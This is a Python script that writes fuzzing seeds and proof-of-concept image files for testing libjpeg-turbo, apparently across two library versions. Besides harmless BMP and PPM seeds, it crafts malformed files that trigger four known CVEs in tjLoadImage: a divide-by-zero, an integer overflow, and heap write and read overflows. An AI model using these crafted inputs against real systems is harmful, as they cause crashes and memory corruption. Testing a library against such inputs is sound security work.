#!/usr/bin/env python3
"""
Generate safe seeds (including 24-bit BMP and low-maxval PPM missing from TV2's
previous corpus) and verified minimal API PoCs for libjpeg-turbo v1.5.90 vs v2.1.5.1.
"""
import argparse
import struct
from pathlib import Path


def make_24bit_bmp(width: int, height: int, pixels: bytes, header_only: bool = False) -> bytes:
    bf_off_bits = 14 + 40
    row_stride = ((width * 3) + 3) & ~3
    image_size = row_stride * height if not header_only else 0
    file_size = bf_off_bits + len(pixels)

    file_hdr = struct.pack("<2sIHHI", b"BM", file_size & 0xFFFFFFFF, 0, 0, bf_off_bits)
    info_hdr = struct.pack(
        "<IiiHHIIiiII",
        40,          # biSize
        width,
        height,
        1,           # biPlanes
        24,          # biBitCount
        0,           # biCompression
        image_size & 0xFFFFFFFF,
        0, 0,
        0, 0,
    )
    return file_hdr + info_hdr + pixels


def main():
    ap = argparse.ArgumentParser(description="Generate TV2 API seeds and PoCs.")
    ap.add_argument("--root", default=".", help="Repository root path")
    args = ap.parse_args()

    root = Path(args.root)
    safe_dir = root / "tv2" / "seeds" / "safe"
    poc_dir = root / "tv2" / "seeds" / "poc_targeted"
    safe_dir.mkdir(parents=True, exist_ok=True)
    poc_dir.mkdir(parents=True, exist_ok=True)

    # Safe seeds missing from original TV2 corpus
    (safe_dir / "seed_24bit.bmp").write_bytes(
        make_24bit_bmp(width=4, height=4, pixels=b"\x10\x20\x30" * 16)
    )
    (safe_dir / "seed_ppm_lowmaxval.ppm").write_bytes(
        b"P6\n2 2\n15\n" + (b"\x0f" * 12)
    )

    # 1. CVE-2018-1152: Divide-by-Zero in tjLoadImage(..., TJPF_RGBA)
    #    biWidth = 1073741824 (0x40000000) -> 32-bit overflow to 0 in alloc_sarray
    (poc_dir / "poc_cve_2018_1152.bmp").write_bytes(
        make_24bit_bmp(width=1073741824, height=1, pixels=b"", header_only=True)
    )

    # 2. CVE-2018-20330: Integer Overflow in tjLoadImage(..., TJPF_RGBA)
    #    pitch = 65536 * 4 = 262144; pitch * 16385 wraps 32-bit signed int
    (poc_dir / "poc_cve_2018_20330.bmp").write_bytes(
        make_24bit_bmp(width=65536, height=16385, pixels=b"", header_only=True)
    )

    # 3. CVE-2021-46822: Heap Buffer Overflow WRITE in tjLoadImage(..., TJPF_GRAY)
    #    16x16 16-bit binary P6 PPM (maxval=65535 > 255)
    (poc_dir / "poc_cve_2021_46822.ppm").write_bytes(
        b"P6\n16 16\n65535\n" + (b"\x00\x01" * (16 * 16 * 3))
    )

    # 4. CVE-2020-13790: Heap Buffer Over-read in tjLoadImage(..., TJPF_RGB)
    #    2x2 binary P6 PPM with maxval=15 and pixel values 0xFF (> 15)
    (poc_dir / "poc_cve_2020_13790.ppm").write_bytes(
        b"P6\n2 2\n15\n" + (b"\xff" * 12)
    )

    print("[+] Generated TV2 safe seeds and API PoCs.")


if __name__ == "__main__":
    main()
